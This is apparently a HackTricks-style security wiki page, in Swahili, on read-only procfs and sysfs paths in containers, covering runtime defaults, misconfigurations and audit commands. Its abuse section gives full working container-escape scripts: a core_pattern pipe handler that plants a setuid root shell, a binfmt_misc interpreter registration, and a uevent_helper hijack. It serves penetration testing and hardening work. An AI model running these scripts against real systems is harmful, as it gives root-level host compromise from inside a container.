# <span class="translation-source-anchor" id="njia-za-mfumo-za-kusoma-tu"></span><span class="translation-source-anchor" id="read-only-system-paths"></span>Njia za Mfumo za Kusoma Pekee

{{#include ../../../../banners/hacktricks-training.md}}

Njia za mfumo za kusoma pekee ni kinga tofauti na njia zilizofichwa. Badala ya kuficha njia kabisa, mazingira ya utekelezaji huifanya ionekane lakini huiweka kwenye mfumo wa faili wa kusoma pekee. Hili ni jambo la kawaida kwa maeneo yaliyochaguliwa ya procfs na sysfs ambapo ufikiaji wa kusoma unaweza kukubalika au kuhitajika kiutendaji, lakini uandishi unaweza kuwa hatari mno.

Lengo lake ni rahisi: violesura vingi vya kernel huwa hatari zaidi vinapoweza kuandikwa. Kipachiko cha kusoma pekee hakiondoi manufaa yote ya upelelezi, lakini huzuia mzigo wa kazi ulioathiriwa kurekebisha faili za msingi zinazoelekezwa kwenye kernel kupitia njia hiyo.

## <span class="translation-source-anchor" id="operation"></span>Uendeshaji

Mazingira ya utekelezaji mara nyingi huweka sehemu za mwonekano wa proc/sys kuwa za kusoma pekee. Kulingana na mazingira ya utekelezaji na mashine mwenyeji, hii inaweza kujumuisha njia kama vile:

- `/proc/sys`
- `/proc/sysrq-trigger`
- `/proc/irq`
- `/proc/bus`

Orodha halisi hutofautiana, lakini mfumo ni uleule: ruhusu mwonekano inapohitajika, na kataza mabadiliko kwa chaguomsingi.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="lab"></span>Jaribio la maabara

Kagua orodha ya njia za kusoma pekee iliyobainishwa na Docker:

```bash
docker inspect <container> | jq '.[0].HostConfig.ReadonlyPaths'
```

Kagua mwonekano wa proc/sys uliopachikwa kutoka ndani ya kontena:

```bash
mount | grep -E '/proc|/sys'
find /proc/sys -maxdepth 2 -writable 2>/dev/null | head
find /sys -maxdepth 3 -writable 2>/dev/null | head
```

## <span class="translation-source-anchor" id="athari-za-usalama"></span><span class="translation-source-anchor" id="security-impact"></span>Athari kwa Usalama

Njia za mfumo za kusoma pekee hupunguza aina nyingi za matumizi mabaya yanayoweza kuathiri mashine mwenyeji. Hata kama mshambulizi anaweza kukagua procfs au sysfs, kutoweza kuandika humo huondoa njia nyingi za moja kwa moja za kufanya mabadiliko yanayohusu vigezo vya kernel, vidhibiti vya kuanguka kwa mfumo, zana saidizi za kupakia moduli, au violesura vingine vya udhibiti. Taarifa bado zinaweza kufichuka, lakini kufanya mabadiliko kutoka ufichuaji wa taarifa hadi kuathiri mashine mwenyeji kunakuwa kugumu zaidi.

## <span class="translation-source-anchor" id="misconfigurations"></span>Mipangilio Isiyo Sahihi

Makosa makuu ni kuondoa ufichaji au kuweka upya njia nyeti ziweze kusomwa na kuandikwa, kufichua maudhui ya proc/sys ya mashine mwenyeji moja kwa moja kupitia vipachiko vya bind vinavyoweza kuandikwa, au kutumia hali zenye ruhusa za juu ambazo kwa hakika hupita mipangilio salama ya chaguomsingi ya mazingira ya utekelezaji. Katika Kubernetes, `procMount: Unmasked` na mizigo ya kazi yenye ruhusa za juu mara nyingi huenda pamoja na ulinzi dhaifu wa proc.<sup>[[2]](#references)</sup> Kosa jingine la kawaida kiutendaji ni kudhani kwamba kwa sababu mazingira ya utekelezaji kwa kawaida hupachika njia hizi kwa hali ya kusoma pekee, mizigo yote ya kazi bado hurithi mpangilio huo wa chaguomsingi.

## <span class="translation-source-anchor" id="abuse"></span>Matumizi Mabaya

Ikiwa ulinzi ni dhaifu, anza kwa kutafuta maingizo ya proc/sys yanayoweza kuandikwa:

```bash
find /proc/sys -maxdepth 3 -writable 2>/dev/null | head -n 50   # Find writable kernel tunables reachable from the container
find /sys -maxdepth 4 -writable 2>/dev/null | head -n 50        # Find writable sysfs entries that may affect host devices or kernel state
```

Maingizo yanayoweza kuandikwa yanapokuwepo, njia muhimu za kufuatilia ni pamoja na:

```bash
cat /proc/sys/kernel/core_pattern 2>/dev/null        # Crash handler path; writable access can lead to host code execution after a crash
cat /proc/sys/kernel/modprobe 2>/dev/null            # Kernel module helper path; useful to evaluate helper-path abuse opportunities
cat /proc/sys/fs/binfmt_misc/status 2>/dev/null      # Whether binfmt_misc is active; writable registration may allow interpreter-based code execution
cat /proc/sys/vm/panic_on_oom 2>/dev/null            # Global OOM handling; useful for evaluating host-wide denial-of-service conditions
cat /sys/kernel/uevent_helper 2>/dev/null            # Helper executed for kernel uevents; writable access can become host code execution
```

Amri hizi zinaweza kufichua nini:

- Maingizo yanayoweza kuandikwa chini ya `/proc/sys` mara nyingi humaanisha kwamba kontena linaweza kubadilisha tabia ya kernel ya mashine mwenyeji badala ya kuikagua tu.
- `core_pattern` ni muhimu hasa kwa sababu thamani inayoweza kuandikwa inayoelekezwa kwa mashine mwenyeji inaweza kutumiwa kuunda njia ya kutekeleza msimbo kwenye mashine mwenyeji kwa kuangusha mchakato baada ya kuweka kidhibiti cha bomba.
- `modprobe` huonyesha zana saidizi inayotumiwa na kernel katika shughuli zinazohusiana na upakiaji wa moduli; ni lengwa la kawaida lenye thamani kubwa inapoweza kuandikwa.
- `binfmt_misc` hukuambia kama usajili wa vitafsiri maalum unawezekana. Ikiwa usajili unaweza kuandikwa, hii inaweza kuwa njia ya kutekeleza msimbo badala ya kuwa uvujaji wa taarifa tu.
- `panic_on_oom` hudhibiti uamuzi wa kernel unaohusu seva pangishi nzima, na kwa hivyo inaweza kugeuza ukosefu wa rasilimali kuwa kunyimwa huduma kwa seva pangishi.
- `uevent_helper` ni mojawapo ya mifano iliyo wazi zaidi ya njia ya msaidizi ya sysfs inayoweza kuandikwa kusababisha utekelezaji katika muktadha wa seva pangishi.

Matokeo ya kuvutia ni pamoja na vigezo vya proc vinavyoonekana kwa seva pangishi au maingizo ya sysfs yanayoweza kuandikwa, ambayo kwa kawaida yanapaswa kuwa ya kusomeka tu. Wakati huo, mzigo wa kazi umehama kutoka mwonekano wa kontena wenye vikwazo na kuelekea uwezo halisi wa kuathiri kernel.

### <span class="translation-source-anchor" id="mfano-kamili-core_pattern-host-escape"></span><span class="translation-source-anchor" id="full-example-core_pattern-host-escape"></span>Mfano Kamili: Kutoroka kwa Seva Pangishi kupitia `core_pattern`

Ikiwa `/proc/sys/kernel/core_pattern` inaweza kuandikwa kutoka ndani ya kontena na inaelekeza kwenye mwonekano wa kernel ya seva pangishi, inaweza kutumiwa vibaya kutekeleza mzigo wa msimbo baada ya hitilafu:

```bash
[ -w /proc/sys/kernel/core_pattern ] || exit 1
overlay=$(mount | sed -n 's/.*upperdir=\([^,]*\).*/\1/p' | head -n1)
cat <<'EOF' > /shell.sh
#!/bin/sh
cp /bin/sh /tmp/rootsh
chmod u+s /tmp/rootsh
EOF
chmod +x /shell.sh
echo "|$overlay/shell.sh" > /proc/sys/kernel/core_pattern
cat <<'EOF' > /tmp/crash.c
int main(void) {
  char buf[1];
  for (int i = 0; i < 100; i++) buf[i] = 1;
  return 0;
}
EOF
gcc /tmp/crash.c -o /tmp/crash
/tmp/crash
ls -l /tmp/rootsh
```

Ikiwa njia hiyo kweli inafikia kernel ya seva pangishi, mzigo wa msimbo hutekelezwa kwenye seva pangishi na kuacha ganda la setuid.

### <span class="translation-source-anchor" id="mfano-kamili-binfmt_misc-registration"></span><span class="translation-source-anchor" id="full-example-binfmt_misc-registration"></span>Mfano Kamili: Usajili wa `binfmt_misc`

Ikiwa `/proc/sys/fs/binfmt_misc/register` inaweza kuandikwa, usajili wa kitafsiri maalum unaweza kusababisha utekelezaji wa msimbo faili inayolingana inapotekelezwa:

```bash
mount | grep binfmt_misc || mount -t binfmt_misc binfmt_misc /proc/sys/fs/binfmt_misc
cat <<'EOF' > /tmp/h
#!/bin/sh
id > /tmp/binfmt.out
EOF
chmod +x /tmp/h
printf ':hack:M::HT::/tmp/h:\n' > /proc/sys/fs/binfmt_misc/register
printf 'HT' > /tmp/test.ht
chmod +x /tmp/test.ht
/tmp/test.ht
cat /tmp/binfmt.out
```

Kwenye `binfmt_misc` inayoweza kuandikwa na inayoonekana kwa seva pangishi, matokeo yake ni utekelezaji wa msimbo kupitia njia ya kitafsiri inayoanzishwa na kernel.

### <span class="translation-source-anchor" id="full-example-uevent_helper"></span>Mfano Kamili: `uevent_helper`

Ikiwa `/sys/kernel/uevent_helper` inaweza kuandikwa, kernel inaweza kuanzisha msaidizi wa njia ya seva pangishi tukio linalolingana linapotokea:

```bash
cat <<'EOF' > /tmp/evil-helper
#!/bin/sh
id > /tmp/uevent.out
EOF
chmod +x /tmp/evil-helper
overlay=$(mount | sed -n 's/.*upperdir=\([^,]*\).*/\1/p' | head -n1)
echo "$overlay/tmp/evil-helper" > /sys/kernel/uevent_helper
echo change > /sys/class/mem/null/uevent
cat /tmp/uevent.out
```

Sababu inayofanya hili kuwa hatari sana ni kwamba njia ya msaidizi hutafutwa kwa mtazamo wa mfumo wa faili wa seva pangishi, badala ya muktadha salama unaohusu kontena pekee.

## <span class="translation-source-anchor" id="checks"></span>Ukaguzi

Ukaguzi huu huamua kama ufichuaji wa procfs/sysfs ni wa kusomeka tu pale inapotarajiwa, na kama mzigo wa kazi bado unaweza kurekebisha violesura nyeti vya kernel.

```bash
docker inspect <container> | jq '.[0].HostConfig.ReadonlyPaths'   # Runtime-declared read-only paths
mount | grep -E '/proc|/sys'                                      # Actual mount options
find /proc/sys -maxdepth 2 -writable 2>/dev/null | head           # Writable procfs tunables
find /sys -maxdepth 3 -writable 2>/dev/null | head                # Writable sysfs paths
```

Mambo ya kuzingatia hapa:

- Mzigo wa kawaida wa kazi ulioimarishwa kiusalama unapaswa kuwa na maingizo machache sana ya proc/sys yanayoweza kuandikwa.
- Njia za `/proc/sys` zinazoweza kuandikwa mara nyingi ni muhimu zaidi kuliko ufikiaji wa kawaida wa kusoma.
- Ikiwa mazingira ya utekelezaji yanasema kuwa njia ni ya kusomeka tu lakini kwa vitendo inaweza kuandikwa, kagua kwa makini uenezaji wa mount, bind mounts na mipangilio ya ruhusa.

## <span class="translation-source-anchor" id="runtime-defaults"></span>Mipangilio Chaguomsingi ya Mazingira ya Uendeshaji

| Mazingira ya uendeshaji / mfumo | Hali chaguomsingi | Tabia chaguomsingi | Njia za kawaida za kudhoofisha mwenyewe |
| --- | --- | --- | --- |
| Docker Engine | Huwashwa kwa chaguomsingi | Docker hufafanua orodha chaguomsingi ya njia za proc zinazohitaji kusomwa tu, ili kulinda maingizo nyeti | kufichua mifumo ya faili ya proc/sys ya mwenyeji, `--privileged` |
| Podman | Huwashwa kwa chaguomsingi | Podman hutumia njia chaguomsingi za kusomwa tu isipokuwa ruhusa zake zipunguzwe waziwazi | `--security-opt unmask=ALL`, mifumo mipana ya faili ya mwenyeji, `--privileged` |
| Kubernetes | Hurithi mipangilio chaguomsingi ya mazingira ya uendeshaji | Hutumia modeli ya njia za kusomwa tu ya mazingira ya uendeshaji ya msingi isipokuwa iwe imedhoofishwa na mipangilio ya Pod au mifumo ya faili ya mwenyeji | `procMount: Unmasked`, shughuli zenye upendeleo, mifumo ya faili ya proc/sys ya mwenyeji inayoweza kuandikwa |
| containerd / CRI-O chini ya Kubernetes | Chaguomsingi ya mazingira ya uendeshaji | Kwa kawaida hutegemea mipangilio chaguomsingi ya OCI/mazingira ya uendeshaji | sawa na safu ya Kubernetes; mabadiliko ya moja kwa moja kwenye usanidi wa mazingira ya uendeshaji yanaweza kudhoofisha tabia hii |

Jambo kuu ni kwamba njia za mfumo za kusomwa tu kwa kawaida huwekwa kama mipangilio chaguomsingi ya mazingira ya uendeshaji, lakini ni rahisi kudhoofisha ulinzi huo kwa kutumia hali za upendeleo au vipachiko vya bind vya mwenyeji.

## <span class="translation-source-anchor" id="references"></span>Marejeleo

- [1] [Uainisho wa Mazingira ya Uendeshaji ya OCI: Usanidi wa Kontena la Linux (maskedPaths / readonlyPaths)](https://github.com/opencontainers/runtime-spec/blob/main/config-linux.md)
- [2] [Marejeleo ya API ya Kubernetes: Pod v1 (SecurityContext.procMount)](https://kubernetes.io/docs/reference/kubernetes-api/workload-resources/pod-v1/)

{{#include ../../../../banners/hacktricks-training.md}}
